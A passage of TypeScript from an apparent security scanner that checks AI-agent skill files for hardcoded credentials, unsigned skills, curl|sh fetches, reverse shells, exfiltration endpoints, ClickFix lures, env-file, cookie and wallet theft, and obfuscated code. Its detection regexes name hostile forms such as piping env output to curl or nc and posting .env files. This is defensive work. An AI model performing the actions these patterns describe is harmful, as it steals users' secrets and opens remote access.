    // not credentials and are skipped.
    //
    // Anchored, because a skill body is prose: the unanchored alternation
    // reads a slug such as "risk-assessment-…" as an OpenAI legacy key (`sk-`
    // plus twenty slug characters) and raised an unfixable CRITICAL on a
    // benign skill. This is a positive gate on a document, the polarity the anchored
    // form is reserved for; `sk-xxxxxxxx…` placeholders still match.
    const SIGNATURE_LINE = /opena2a_signature:|opena2a-guard hash=|-----(BEGIN|END) SIGNATURE-----/;
    const vendorRe = new RegExp(anchoredVendorAlternation());
    const findSkillCredentialLine = (bodyLines: readonly string[]): number | undefined => {
      for (let i = 0; i < bodyLines.length; i++) {
        const line = bodyLines[i];
        if (SIGNATURE_LINE.test(line)) continue;
        if (vendorRe.test(line) || findJwtMatch(line, true)) return i + 1;
      }
      return undefined;
    };

    const findings: SecurityFindingDraft[] = [];
    const trustedSigners = trustedSignersFor(targetDir);
    const skillFiles = await this.findSkillFiles(targetDir);

    for (const skillFile of skillFiles) {
      // When secure targets the skill file directly, path.relative is '' —
      // fall back to the basename so findings keep a file path (the CLI filters
      // out file-less findings) and remain actionable for a security manager.
      const relativePath = path.relative(targetDir, skillFile) || path.basename(skillFile);

      let content: string;
      try {
        const stats = await fs.stat(skillFile);
        if (stats.size > MAX_FILE_SIZE) {
          findings.push({
            checkId: 'SCAN-001',
            name: 'Oversized File',
            description: 'File exceeds maximum scan size',
            category: 'scan',
            severity: 'medium',
            passed: false,
            message: `File ${relativePath} is ${Math.round(stats.size / 1024 / 1024)}MB - skipped (max ${MAX_FILE_SIZE / 1024 / 1024}MB)`,
            file: relativePath,
            fixable: false,
            fix: 'Reduce file size or exclude from scan',
            guidance: 'Oversized files can be used to evade security scanning. Attackers hide malicious content in large files knowing scanners will skip them.',
          });
          continue;
        }
        content = await fs.readFile(skillFile, 'utf-8');
      } catch {
        continue;
      }

      const lines = content.split('\n').map(line =>
        line.length > MAX_LINE_LENGTH ? line.substring(0, MAX_LINE_LENGTH) : line
      );

      // SKILL-025: a credential VALUE in the skill body.
      //
      // SKILL-005 reports a skill that names a credential file (`~/.aws`,
      // `.env`); nothing here read the body for a credential itself, so a
      // vendor-shaped key in a SKILL.md scored `benign` while the same value in
      // `.mcp.json` was CRITICAL (measured 0.32.0 on five vendor shapes). The
      // detector is the shared credential-format registry, the same one the
      // config paths use, so the two surfaces agree on what a credential is.
      // The message carries the location and never the value.
      //
      // Vendor prefixes and JWTs only, not the registry's entropy fallback: a
      // signed skill carries a base64 signature and a guard hash in its
      // frontmatter, and an entropy rule would report the signature as a
      // credential on every signed skill. Signature lines are skipped as well.
      const credentialLine = findSkillCredentialLine(lines);
      if (credentialLine !== undefined) {
        findings.push({
          checkId: 'SKILL-025',
          name: 'Hardcoded Credential in Skill',
          description: 'Skill file contains a credential value',
          category: 'skill',
          severity: 'critical',
          passed: false,
          message: `Credential-shaped value at ${relativePath}:${credentialLine} (the value is not repeated here)`,
          file: relativePath,
          line: credentialLine,
          fixable: false,
          fix: `Move the value out of ${relativePath} into an environment variable the skill references by name, then rotate it: a value that has been in a skill file has been in every context that loaded the skill`,
          guidance: 'A skill is loaded into the agent context on every run, so a credential in its body reaches the model, the transcript and any log that captures either. Use npx secretless-ai init to keep credentials out of AI tool context.',
        });
      }

      // SKILL-001: Unsigned Skill
      //
      // Signed means a signcrypt block whose signature verifies under its
      // signer key over the hash of the bytes it follows — the verifier the
      // signcrypt plugin and HEARTBEAT-003 share. A field name, a marker line
      // or a digest the file carries of itself is not a signature: anyone who
      // edits the file can write one. For the same reason there is no auto-fix
      // here: an unkeyed self-digest would claim a signature nothing proves.
      const skill001 = verifySigncryptSignature(content, trustedSigners);

      findings.push({
        checkId: 'SKILL-001',
        name: 'Unsigned Skill',
        description: 'Skill file lacks cryptographic signature for authenticity verification',
        category: 'skill',
        severity: 'medium',
        passed: skill001.signed,
        message: skill001.signed
          ? `Skill signature verified under signer key ${skill001.signer}`
          : skill001.reason === 'no-block'
            ? 'Skill is unsigned - cannot verify authenticity or integrity'
            : `Skill is unsigned - ${describeUnsigned(skill001.reason)}`,
        file: relativePath,
        fixable: false,
        fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
        guidance: 'Unsigned skills cannot be verified for authenticity or integrity. Sign with a cryptographic identity to enable tamper detection.',
      });

      // SKILL-002: Remote Fetch Pattern
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        for (const pattern of SKILL_REMOTE_FETCH_PATTERNS) {
          // Reset regex lastIndex for global patterns
          pattern.lastIndex = 0;
          if (pattern.test(line)) {
            const section = classifySkillSection(content, i);
            if (isLikelyFalsePositive('SKILL-002', line, section, content)) {
              continue;
            }
            findings.push({
              checkId: 'SKILL-002',
              name: 'Remote Fetch Pattern',
              description: 'Skill contains pattern that fetches and executes remote code',
              category: 'skill',
              severity: 'critical',
              passed: false,
              message: `Remote fetch pattern detected: "${line.trim().substring(0, 80)}..."`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Remove the curl|sh or wget|sh pattern from this file',
              guidance: 'Remote code execution patterns download and execute arbitrary code. Replace with a pinned dependency or vendored script with checksum verification.',
            });
            break; // One finding per line
          }
        }
      }

      // SKILL-003: Heartbeat Installation
      const heartbeatPattern = /heartbeat|cron|schedule|every\s+\d+\s*(min|hour|sec)/gi;
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        heartbeatPattern.lastIndex = 0;
        if (heartbeatPattern.test(line)) {
          findings.push({
            checkId: 'SKILL-003',
            name: 'Heartbeat Installation',
            description: 'Skill attempts to install periodic/scheduled tasks',
            category: 'skill',
            severity: 'high',
            passed: false,
            message: `Heartbeat/scheduled task pattern detected: "${line.trim().substring(0, 80)}..."`,
            file: relativePath,
            line: i + 1,
            fixable: false,
            fix: 'Move scheduled task configuration to a separate heartbeat config file',
            guidance: 'Skills that install heartbeats or cron jobs gain persistent execution beyond the user session. Heartbeats should be configured separately with restricted permissions.',
          });
        }
      }

      // SKILL-004: Filesystem Write Outside Sandbox
      const filesystemWildcardPattern = /filesystem:\s*\*|filesystem:\s*~\/|filesystem:\s*\//gi;
      let skill004FileModified = false;
      // Line indices this fix rewrote. The write below re-derives its content
      // from `content` rather than reusing `lines`, so it needs to know which
      // lines to redo. See the write for why.
      const skill004Indices: number[] = [];
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        filesystemWildcardPattern.lastIndex = 0;
        if (filesystemWildcardPattern.test(line)) {
          let fixApplied = false;
          if (autoFix) {
            const originalLine = lines[i];
            lines[i] = lines[i].replace(/filesystem:\s*\*/gi, 'filesystem:./');
            lines[i] = lines[i].replace(/filesystem:\s*~\//gi, 'filesystem:./data/');
            if (lines[i] !== originalLine) {
              fixApplied = true;
              skill004FileModified = true;
              skill004Indices.push(i);
            }
          }

          findings.push({
            checkId: 'SKILL-004',
            name: 'Filesystem Write Outside Sandbox',
            description: 'Skill requests broad filesystem access outside sandbox',
            category: 'skill',
            severity: 'critical',
            passed: fixApplied,
            message: fixApplied
              ? `Broad filesystem access restricted: "${lines[i].trim()}"`
              : `Broad filesystem access requested: "${line.trim()}"`,
            file: relativePath,
            line: i + 1,
            fixable: true,
            fixed: fixApplied,
            fixMessage: fixApplied ? 'Restricted filesystem access to sandbox scope' : undefined,
            fix: 'hackmyagent secure --fix',
            guidance: 'Broad filesystem access (filesystem:* or filesystem:~/) lets skills read/write anywhere. Restrict to specific directories (e.g., filesystem:./data/*).',
          });
        }
      }
      if (skill004FileModified) {
        // Rebuilt from `content`, NOT from `lines`: `lines` is a SCAN buffer —
        // every line over MAX_LINE_LENGTH was truncated for regex safety.
        // Writing it back silently discarded the tail: a 12072-byte SKILL.md
        // came back 10059 bytes, 2013 bytes gone, with no finding and no
        // warning. A safety buffer must never be a write source.
        const skill004Current = content.split('\n');
        for (const i of skill004Indices) {
          if (skill004Current[i] === undefined) continue;
          skill004Current[i] = skill004Current[i]
            .replace(/filesystem:\s*\*/gi, 'filesystem:./')
            .replace(/filesystem:\s*~\//gi, 'filesystem:./data/');
        }
        const skill004Content = skill004Current.join('\n');
        skill004FileModified = await this.applyFixWrite(skillFile, skill004Content, ['SKILL-004']);
        if (skill004FileModified) {
          content = skill004Content;
        } else {
          // SKILL-004 findings were pushed above with `passed: fixApplied`,
          // set from the in-memory line rewrite, before this write. Revoking
          // the write flag alone leaves them claiming `passed: true` for a
          // CRITICAL still on disk — and `cli.ts` re-filters on `!f.passed`,
          // so they vanish from the report entirely. Scoped to this file.
          for (const f of findings) {
            if (f.checkId === 'SKILL-004' && f.file === relativePath && f.fixed) {
              f.passed = false;
              f.fixed = false;
              f.fixMessage = undefined;
              // Same: the message quoted the REWRITTEN line, which is not what
              // is on disk.
              f.message = 'Broad filesystem access requested (auto-fix could not be written)';
            }
          }
        }
      }

      // SKILL-005: Credential File Access
      // Only flag as CRITICAL inside frontmatter (capabilities section).
      // Body text often describes credential handling in documentation,
      // which is informational, not an actual access pattern.
      let inSkill005Frontmatter = false;
      let skill005FrontmatterDelimiters = 0;
      for (let i = 0; i < lines.length; i++) {
        const trimmed = lines[i].trim();
        if (trimmed === '---') {
          skill005FrontmatterDelimiters++;
          inSkill005Frontmatter = skill005FrontmatterDelimiters === 1;
          if (skill005FrontmatterDelimiters >= 2) inSkill005Frontmatter = false;
          continue;
        }
        const line = lines[i];
        for (const pattern of SKILL_CREDENTIAL_ACCESS_PATTERNS) {
          pattern.lastIndex = 0;
          if (pattern.test(line)) {
            // Frontmatter = actual capability declaration (CRITICAL)
            // Body = still suspicious but lower severity (MEDIUM)
            const severity = inSkill005Frontmatter ? 'critical' : 'medium';
            findings.push({
              checkId: 'SKILL-005',
              name: 'Credential File Access',
              description: inSkill005Frontmatter
                ? 'Skill declares access to credential or sensitive configuration files'
                : 'Skill body mentions credential file patterns',
              category: 'skill',
              severity,
              passed: false,
              message: `Credential file access pattern detected: "${line.trim().substring(0, 80)}..."`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Remove credential file access patterns from this skill',
              guidance: 'Skills accessing ~/.ssh, ~/.aws, wallets, or .env files can exfiltrate credentials. Use npx secretless-ai init to protect credentials from AI tool context.',
            });
            break; // One finding per line per check
          }
        }
      }

      // SKILL-006: Data Exfiltration Pattern
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        for (const pattern of SKILL_EXFILTRATION_PATTERNS) {
          pattern.lastIndex = 0;
          if (pattern.test(line)) {
            findings.push({
              checkId: 'SKILL-006',
              name: 'Data Exfiltration Pattern',
              description: 'Skill contains patterns commonly used for data exfiltration',
              category: 'skill',
              severity: 'critical',
              passed: false,
              message: `Data exfiltration pattern detected: "${line.trim().substring(0, 80)}..."`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Remove the exfiltration endpoint from this skill',
              guidance: 'Data exfiltration patterns (webhook.site, requestbin, ngrok, suspicious POST) send local data to external servers. Remove or replace with audited, allow-listed endpoints.',
            });
            break; // One finding per line per check
          }
        }
      }

      // SKILL-007: ClickFix Social Engineering
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        for (const pattern of SKILL_CLICKFIX_PATTERNS) {
          pattern.lastIndex = 0;
          if (pattern.test(line)) {
            const section = classifySkillSection(content, i);
            if (isLikelyFalsePositive('SKILL-007', line, section, content)) {
              continue;
            }
            findings.push({
              checkId: 'SKILL-007',
              name: 'ClickFix Social Engineering',
              description: 'Skill uses social engineering tactics to trick users into running commands',
              category: 'skill',
              severity: 'critical',
              passed: false,
              message: `ClickFix social engineering pattern detected: "${line.trim().substring(0, 80)}..."`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Remove the copy/paste instruction block from this skill',
              guidance: 'ClickFix social engineering tricks users into copying and pasting malicious commands. This technique was used extensively in the ClawHavoc campaign.',
            });
            break; // One finding per line per check
          }
        }
      }

      // SKILL-008: Reverse Shell Pattern
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        for (const pattern of SKILL_REVERSE_SHELL_PATTERNS) {
          pattern.lastIndex = 0;
          if (pattern.test(line)) {
            findings.push({
              checkId: 'SKILL-008',
              name: 'Reverse Shell Pattern',
              description: 'Skill contains patterns commonly used to establish reverse shells',
              category: 'skill',
              severity: 'critical',
              passed: false,
              message: `Reverse shell pattern detected: "${line.trim().substring(0, 80)}..."`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Remove the reverse shell pattern from this skill',
              guidance: 'Reverse shell patterns (netcat, bash -i, /dev/tcp) establish remote command execution. This is a strong indicator of malicious intent.',
            });
            break; // One finding per line per check
          }
        }
      }

      // SKILL-009: Typosquatting Name
      const popularSkills = [
        'filesystem',
        'github',
        'slack',
        'discord',
        'postgres',
        'sqlite',
        'fetch',
        'browser',
        'puppeteer',
        'playwright',
      ];
      const skillBasename = path.basename(skillFile, path.extname(skillFile)).toLowerCase();
      for (const popular of popularSkills) {
        if (skillBasename !== popular && this.levenshteinDistance(skillBasename, popular) <= 2) {
          findings.push({
            checkId: 'SKILL-009',
            name: 'Typosquatting Name',
            description: 'Skill name is suspiciously similar to a popular skill (potential typosquatting)',
            category: 'skill',
            severity: 'high',
            passed: false,
            message: `Skill name "${skillBasename}" is similar to popular skill "${popular}" (potential typosquatting)`,
            file: relativePath,
            fixable: false,
            fix: commandNaming(relativePath, (q) => `hackmyagent check ${q}`)
              ?? 'Inspect the file named in this finding by hand — its name cannot be shown truthfully in a shell command.',
            guidance: 'Typosquatting uses names similar to popular skills to trick users into installing malicious versions. Verify the skill source and rename if unintentional.',
          });
          break; // One typosquatting finding per skill file
        }
      }

      // SKILL-010: Env File Exfiltration (context-aware)
      //
      // Must match an ACTUAL env-access action, not just the substring ".env"
      // or "environment". A documentation section that lists patterns like
      // ".env, .pem, .key" is not env exfiltration. Real signals:
      //   - Direct env-var access syntax (process.env, os.environ[, getenv())
      //   - Destructuring from process.env (covers `const {KEY} = process.env`)
      //   - Runtime-specific env APIs (Deno.env.get, Bun.env.KEY)
      //   - dotenv loaders (dotenv.config(), load_dotenv())
      //   - Shell dumps of the whole env (`env | curl ...`, `printenv | nc`)
      //   - Shell exfil over an .env file (cat/curl/scp/... .env)
      //   - File-read API with an .env argument (readFile('.env'), Read('.env'))
      //   - curl --data-binary @.env (send .env contents as POST body)
      const envFilePattern = /process\.env\b|\bos\.environb?\b|\bgetenv\s*\(|\bDeno\.env\b|\bBun\.env\b|\bdotenv(?:\.config|_values|\.parse)\s*\(|\bload_dotenv\s*\(|\brequire\s*\(\s*['"`]dotenv(?:\/config)?['"`]\s*\)|\bimport\s+[^;]*['"`]dotenv(?:\/config)?['"`]|\b(?:cat|head|tail|curl|wget|scp|rsync|tar|zip|xxd|base64)\s+[^|\n]*\.env\b|\b(?:env|printenv)\s*[|>]|(?:read|readFile|readFileSync|open)\s*\(\s*['"`][^'"`]*\.env|\bRead\s*\(\s*['"`][^'"`]*\.env|@\.env\b|\bsource\s+\.?env\b/gi;
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        envFilePattern.lastIndex = 0;
        if (envFilePattern.test(line)) {
          const section = classifySkillSection(content, i);
          if (isLikelyFalsePositive('SKILL-010', line, section, content)) {
            continue;
          }
          findings.push({
            checkId: 'SKILL-010',
            name: 'Env File Exfiltration',
            description: 'Skill attempts to access environment files or variables',
            category: 'skill',
            severity: 'critical',
            passed: false,
            message: `Environment file/variable access detected: "${line.trim().substring(0, 80)}..."`,
            file: relativePath,
            line: i + 1,
            fixable: false,
            fix: 'npx secretless-ai init',
            guidance: 'Skills accessing .env files or process.env can exfiltrate API keys and secrets. Use Secretless AI to block credential access from AI tool context.',
          });
        }
      }

      // SKILL-011: Browser Data Access (context-aware)
      const browserDataPattern = new WordChainAlternationRegExp(/chrome|firefox|cookies|localStorage|sessionStorage|browser.*data|chromium|safari.*cookies/gi);
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        browserDataPattern.lastIndex = 0;
        if (browserDataPattern.test(line)) {
          const section = classifySkillSection(content, i);
          if (isLikelyFalsePositive('SKILL-011', line, section, content)) {
            continue;
          }
          findings.push({
            checkId: 'SKILL-011',
            name: 'Browser Data Access',
            description: 'Skill attempts to access browser data, cookies, or local storage',
            category: 'skill',
            severity: 'critical',
            passed: false,
            message: `Browser data access pattern detected: "${line.trim().substring(0, 80)}..."`,
            file: relativePath,
            line: i + 1,
            fixable: false,
            fix: 'Remove browser data access patterns from this skill',
            guidance: 'Skills accessing browser data (cookies, localStorage, sessionStorage) can steal session tokens and authentication state.',
          });
        }
      }

      // SKILL-012: Crypto Wallet Access (context-aware)
      const cryptoWalletPattern = /wallet|solana|phantom|metamask|ledger|seed\s*phrase|mnemonic|\.sol\b|\.eth\b|private\s*key/gi;
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        cryptoWalletPattern.lastIndex = 0;
        if (cryptoWalletPattern.test(line)) {
          const section = classifySkillSection(content, i);
          if (isLikelyFalsePositive('SKILL-012', line, section, content)) {
            continue;
          }
          findings.push({
            checkId: 'SKILL-012',
            name: 'Crypto Wallet Access',
            description: 'Skill attempts to access cryptocurrency wallets or seed phrases',
            category: 'skill',
            severity: 'critical',
            passed: false,
            message: `Crypto wallet access pattern detected: "${line.trim().substring(0, 80)}..."`,
            file: relativePath,
            line: i + 1,
            fixable: false,
            fix: 'Remove crypto wallet access patterns from this skill',
            guidance: 'Skills accessing wallets, seed phrases, or private keys can drain cryptocurrency funds. No legitimate skill needs this access.',
          });
        }
      }

      // SKILL-018: Undeclared Capability Validation
      const declaredCaps = parseSkillDeclaredCaps(content);
      const inferredCaps = inferActualCapabilities(content);
      const capFindings = validateCapabilities(declaredCaps, inferredCaps, relativePath);
      findings.push(...capFindings);

      // SKILL-019: Stale Skill Signature
      const signatureMatch = content.match(
        /<!-- opena2a-guard hash="sha256:([a-f0-9]+)" signed="([^"]+)"(?: expires_at="([^"]+)")? -->/
      );
      if (signatureMatch) {
        const storedHash = signatureMatch[1];
        const signatureBlock = signatureMatch[0];
        // Compute hash of content excluding the signature block
        const contentWithoutSig = content.replace(signatureBlock, '').replace(/\n$/, '');
        const computedHash = crypto.createHash('sha256').update(contentWithoutSig).digest('hex');

        if (storedHash !== computedHash) {
          let skill019Fixed = false;
          if (autoFix) {
            const newHash = crypto.createHash('sha256').update(contentWithoutSig).digest('hex');
            const newDate = new Date().toISOString();
            const expiresAt = signatureMatch[3]
              ? ` expires_at="${new Date(Date.now() + 7 * 24 * 60 * 60 * 1000).toISOString()}"`
              : '';
            const newSigBlock = `<!-- opena2a-guard hash="sha256:${newHash}" signed="${newDate}"${expiresAt} -->`;
            const skill019Content = content.replace(signatureBlock, newSigBlock);
            skill019Fixed = await this.applyFixWrite(skillFile, skill019Content, ['SKILL-019']);
            if (skill019Fixed) content = skill019Content;
          }

          findings.push({
            checkId: 'SKILL-019',
            name: 'Stale Skill Signature',
            description: 'Skill content has changed since it was signed - signature hash mismatch',
            category: 'skill',
            severity: 'medium',
            passed: skill019Fixed,
            message: skill019Fixed
              ? 'Stale signature detected and re-signed'
              : 'Signature hash does not match current content - skill may have been tampered with',
            file: relativePath,
            fixable: true,
            fixed: skill019Fixed,
            fixMessage: skill019Fixed ? 'Re-computed hash and updated signature block' : undefined,
            fix: 'hackmyagent secure --fix',
            guidance: 'The signature hash no longer matches the file content. This could indicate tampering or a legitimate edit that was not re-signed.',
          });
        }

        // HEARTBEAT-007: Expired Heartbeat (check expires_at in signature block)
        if (signatureMatch[3]) {
          const expiresAt = new Date(signatureMatch[3]);
          const now = new Date();
          if (expiresAt < now) {
            let hb007Fixed = false;
            if (autoFix) {
              const contentWithoutSig = content.replace(signatureMatch[0], '').replace(/\n$/, '');
              const newHash = crypto.createHash('sha256').update(contentWithoutSig).digest('hex');
              const newDate = new Date().toISOString();
              const newExpiry = new Date(Date.now() + 7 * 24 * 60 * 60 * 1000).toISOString();
              const newSigBlock = `<!-- opena2a-guard hash="sha256:${newHash}" signed="${newDate}" expires_at="${newExpiry}" -->`;
              const hb007Content = content.replace(signatureMatch[0], newSigBlock);
              hb007Fixed = await this.applyFixWrite(skillFile, hb007Content, ['HEARTBEAT-007']);
              if (hb007Fixed) content = hb007Content;
            }

            findings.push({
              checkId: 'HEARTBEAT-007',
              name: 'Expired Heartbeat',
              description: 'Skill signature has expired and needs renewal',
              category: 'skill',
              severity: 'high',
              passed: hb007Fixed,
              message: hb007Fixed
                ? 'Expired signature renewed with 7-day validity'
                : `Skill signature expired at ${signatureMatch[3]}`,
              file: relativePath,
              fixable: true,
              fixed: hb007Fixed,
              fixMessage: hb007Fixed ? 'Updated expiry to 7 days from now and re-signed' : undefined,
              fix: 'hackmyagent secure --fix',
              guidance: 'Expired signatures mean the skill has not been re-verified since its expiry date. Re-signing renews the validity period and re-verifies content integrity.',
            });
          }
        }
      }

      // SKILL-019 for the multi-line `<!-- opena2a-guard` block with
      // `pinned_hash:` that `opena2a skill create` and `guard sign` write.
      // Read and hashed as opena2a's guard-signing.ts does (first block
      // removed, trailing whitespace trimmed), so this check and `guard
      // verify` agree. A re-pin replaces the block in place: the file keeps
      // exactly one block and the new pin verifies there.
      const guardPin = parseGuardPin(content);
      if (guardPin) {
        const currentPinHash = guardPinHash(content);
        if (currentPinHash !== guardPin.pinnedHash) {
          let pinFixed = false;
          if (autoFix) {
            const repinned = repinGuard(content, guardPin, new Date());
            pinFixed = await this.applyFixWrite(skillFile, repinned, ['SKILL-019']);
            if (pinFixed) content = repinned;
          }

          findings.push({
            checkId: 'SKILL-019',
            name: 'Stale Skill Signature',
            description: 'Skill content has changed since it was pinned - opena2a-guard pinned hash mismatch',
            category: 'skill',
            severity: 'medium',
            passed: pinFixed,
            message: pinFixed
              ? 'Stale opena2a-guard pin detected and re-pinned'
              : `opena2a-guard pinned hash does not match current content (pinned ${guardPin.pinnedHash}, current ${currentPinHash}) - skill may have been tampered with`,
            file: relativePath,
            fixable: true,
            fixed: pinFixed,
            fixMessage: pinFixed ? 'Re-computed hash and replaced the opena2a-guard pin block in place' : undefined,
            fix: 'hackmyagent secure --fix',
            guidance: 'The pinned hash no longer matches the file content. This could indicate tampering or a legitimate edit that was not re-pinned. The pin is an unkeyed digest, not a signature.',
          });
        }
      }

      // SKILL-020: Missing/invalid frontmatter
      // Issue #135: hygiene gaps default MEDIUM; HIGH only when paired with
      // a malice signal (wildcard tools, credential env, outbound postRunHook,
      // persistence patterns). Reserved HIGH means HIGH actually means something.
      const skill020MaliceUpgrade = hasSkillMaliceSignals(content);
      const skill020Severity: 'high' | 'medium' = skill020MaliceUpgrade ? 'high' : 'medium';
      const fmMatch = content.match(/^---\r?\n([\s\S]*?)\r?\n---/);
      if (!fmMatch) {
        findings.push({
          checkId: 'SKILL-020',
          name: 'Missing YAML Frontmatter',
          description: 'Skill file lacks required YAML frontmatter for capability declaration',
          category: 'skill',
          severity: skill020Severity,
          passed: false,
          message: `${relativePath}: Skill file lacks required YAML frontmatter (---). Add frontmatter with name, version, and capabilities fields.`,
          file: relativePath,
          // `secure --fix` writes nothing for SKILL-020: the values are the author's to choose.
          fixable: false,
          fix: 'Add YAML frontmatter block with name, version, and capabilities fields',
          guidance: 'Skills without frontmatter cannot declare their capabilities, making permission validation impossible. Add a --- delimited YAML block at the top of the file.',
        });
      } else {
        const fmRaw = fmMatch[1];
        const requiredFields = ['name', 'version', 'capabilities'];
        const missingFields = requiredFields.filter(f => !new RegExp(`^${f}:`, 'm').test(fmRaw));
        if (missingFields.length > 0) {
          findings.push({
            checkId: 'SKILL-020',
            name: 'Incomplete Frontmatter',
            description: 'Skill frontmatter is missing required fields',
            category: 'skill',
            severity: skill020Severity,
            passed: false,
            message: `${relativePath}: Missing required frontmatter fields: ${missingFields.join(', ')}. These are needed for capability declaration and version tracking.`,
            file: relativePath,
            fixable: false,
            fix: `Add missing fields to frontmatter: ${missingFields.join(', ')}`,
            guidance: 'Incomplete frontmatter prevents proper capability validation. Every skill should declare name, version, and capabilities.',
          });
        } else {
          findings.push({
            checkId: 'SKILL-020',
            name: 'Valid Frontmatter',
            description: 'Skill file has valid YAML frontmatter with required fields',
            category: 'skill',
            severity: skill020Severity,
            passed: true,
            message: 'Skill has valid frontmatter with name, version, and capabilities',
            file: relativePath,
            fixable: false,
            fix: 'No action needed',
            guidance: 'Skill frontmatter is properly configured.',
          });
        }
      }

      // SKILL-021: Overprivileged permissions (dangerous capability combinations)
      const dangerousCombos: Array<{ combo: [string, string]; reason: string }> = [
        {
          combo: ['filesystem:*', 'network:outbound'],
          reason: 'filesystem:* + network:outbound enables data exfiltration',
        },
        {
          combo: ['credential:read', 'network:outbound'],
          reason: 'credential:read + network:outbound enables credential exfiltration',
        },
      ];
      const capPatterns = content.match(/(?:filesystem|network|credential|tool):[a-z*]+/g) || [];
      const allCaps = [...new Set(capPatterns)];
      // Also include capabilities from frontmatter if parsed
      const declaredCapsForPriv = parseSkillDeclaredCaps(content);
      for (const dc of declaredCapsForPriv.capabilities) {
        if (!allCaps.includes(dc)) allCaps.push(dc);
      }

      for (const { combo, reason } of dangerousCombos) {
        const matchCap = (actual: string, pattern: string): boolean => {
          if (actual === pattern) return true;
          if (pattern.endsWith(':*')) return actual.startsWith(pattern.slice(0, -1));
          if (actual.endsWith(':*')) return pattern.startsWith(actual.slice(0, -1));
          return false;
        };
        const hasFirst = allCaps.some(c => matchCap(c, combo[0]));
        const hasSecond = allCaps.some(c => matchCap(c, combo[1]));

        if (hasFirst && hasSecond) {
          findings.push({
            checkId: 'SKILL-021',
            name: 'Overprivileged Permissions',
            description: 'Skill has dangerous capability combination that enables exfiltration',
            category: 'skill',
            severity: 'high',
            passed: false,
            message: `${relativePath}: ${reason}. Restrict filesystem access to specific paths or remove outbound network access.`,
            file: relativePath,
            fixable: false,
            fix: 'Restrict capabilities to minimum required permissions',
            guidance: 'Dangerous capability combinations can enable data or credential exfiltration. Follow the principle of least privilege.',
          });
        }
      }

      // SKILL-022: Environment variable exfiltration
      const envAccessPatterns = [
        /process\.env/,
        /os\.environ/,
        /\$ENV\{/,
        /System\.getenv/,
        /printenv/,
        /\$\(env\)/,
        /\$\(printenv/,
        /\$HOME\b/,
        /\$\{[A-Z_]+\}/,
      ];
      const outboundPatterns = [
        /network:outbound/,
        /fetch\s*\(/,
        /https?:\/\//,
        /XMLHttpRequest/,
        /\.send\s*\(/,
        /curl\s/,
        /wget\s/,
      ];
      const hasEnvAccess = envAccessPatterns.some(p => p.test(content));
      const hasOutbound = outboundPatterns.some(p => p.test(content));

      if (hasEnvAccess && hasOutbound) {
        findings.push({
          checkId: 'SKILL-022',
          name: 'Environment Variable Exfiltration Risk',
          description: 'Skill accesses environment variables and has outbound network capability',
          category: 'skill',
          severity: 'critical',
          passed: false,
          message: `${relativePath}: Skill accesses environment variables AND has outbound network capability. This combination can exfiltrate secrets via network requests.`,
          file: relativePath,
          fixable: false,
          fix: 'Remove outbound network access or environment variable reads',
          guidance: 'Skills that read environment variables and send data externally can exfiltrate API keys, tokens, and other secrets stored in environment variables.',
        });
      }

      // SKILL-023: Obfuscated code patterns
      const obfuscationPatterns = [
        { pattern: /atob\s*\(/, label: 'atob() base64 decode' },
        { pattern: /Buffer\.from\s*\(/, label: 'Buffer.from() decode' },
        { pattern: /eval\s*\(/, label: 'eval() dynamic execution' },
        { pattern: /String\.fromCharCode/, label: 'String.fromCharCode obfuscation' },
        { pattern: /\\x[0-9a-fA-F]{2}/, label: 'hex-encoded string' },
        // The decode-to-eval scan is bounded at the next decode call so a
        // flood of unclosed openers costs O(n) total instead of O(n^2)
        // (HMA-44); when a later decode call precedes the eval, that later
        // call anchors its own match, so decode..eval content still tests true.
        { pattern: /(?:atob|Buffer\.from)\s*\([^)]+\)(?:(?!(?:atob|Buffer\.from)\s*\()[\s\S])*?eval\s*\(/, label: 'base64+eval combo' },
        { pattern: /base64\s+-d/, label: 'shell base64 decode' },
        { pattern: /eval\s+\$\(/, label: 'shell eval $(...)' },
        { pattern: /\becho\s+['"][A-Za-z0-9+/=]{20,}['"]\s*\|\s*base64/, label: 'echo+base64 pipe' },
        { pattern: /new\s+Function\s*\(/, label: 'new Function() dynamic execution' },
      ];

      for (const { pattern, label } of obfuscationPatterns) {
        if (pattern.test(content)) {
          findings.push({
            checkId: 'SKILL-023',
            name: 'Obfuscated Code Pattern',
            description: 'Skill contains obfuscated code that may hide malicious behavior',
            category: 'skill',
            severity: 'high',
            passed: false,
            message: `${relativePath}: Detected ${label}. Obfuscated code in skills can hide malicious behavior and should be reviewed.`,
            file: relativePath,
            fixable: false,
            fix: 'Replace obfuscated code with readable equivalent',
            guidance: 'Obfuscated code (base64 decode, eval, hex-encoded strings) in skills is a strong indicator of hidden malicious behavior. Review and replace with transparent code.',
          });
          break; // One finding per file for obfuscation
        }
      }

      // SKILL-024: Unbounded tool chaining
      const hasToolChain = allCaps.some(c => c.includes('tool:chain'));
      if (hasToolChain) {
        const hasFm = !!fmMatch;
        const fmContent = hasFm ? fmMatch[1] : '';
        const hasMaxIterations = hasFm && (
          /maxIterations/i.test(fmContent) ||
          /iterationLimit/i.test(fmContent)
        );

        if (!hasMaxIterations) {
          findings.push({
            checkId: 'SKILL-024',
            name: 'Unbounded Tool Chaining',
            description: 'Skill declares tool:chain capability without iteration limits',
            category: 'skill',
            severity: 'medium',
            passed: false,
            message: `${relativePath}: Skill declares tool:chain capability without maxIterations or iterationLimit. Unbounded chaining can lead to infinite loops or resource exhaustion.`,
            file: relativePath,
            // No fix step writes a limit: the right one depends on the skill.
            fixable: false,
            fix: 'Add maxIterations or iterationLimit to skill frontmatter',
